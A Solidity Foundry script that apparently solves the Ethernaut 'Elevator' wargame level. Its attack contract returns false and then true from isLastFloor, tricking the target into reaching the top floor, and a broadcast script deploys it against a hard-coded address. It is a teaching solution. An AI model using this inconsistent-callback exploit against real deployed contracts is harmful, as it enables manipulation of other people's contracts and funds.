// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Elevator} from "../src/Elevator.sol";
import { Script } from "forge-std/Script.sol";
import { console } from "forge-std/console.sol";
import { Building } from "../src/Elevator.sol";



contract Attack is Building {

    Elevator elevator ;

    constructor(address _elevator) {
        elevator = Elevator(_elevator);
    }


    bool isSecondCall = false;

    function attack(uint256 _floor) external {
        elevator.goTo(_floor);
    }

    function isLastFloor(uint256 /*_floor*/) external override returns(bool){
        if(!isSecondCall){
            isSecondCall = true;
            return false;
        }else{
            return true;
        }
        
        
    }

}


contract ElevationSolution is Script{

    Elevator elevator = Elevator(0xC489d05e49421F7B2b9a7D631410E3b05c656D84);

    function run () external {
        vm.startBroadcast(vm.envUint("PRIVATE_KEY"));
        Attack attack = new Attack(address(elevator));
        attack.attack(1);

        console.log("Elevator is at floor: ", elevator.floor());
        console.log("Is top floor: ", elevator.top());
        vm.stopBroadcast();
    }

}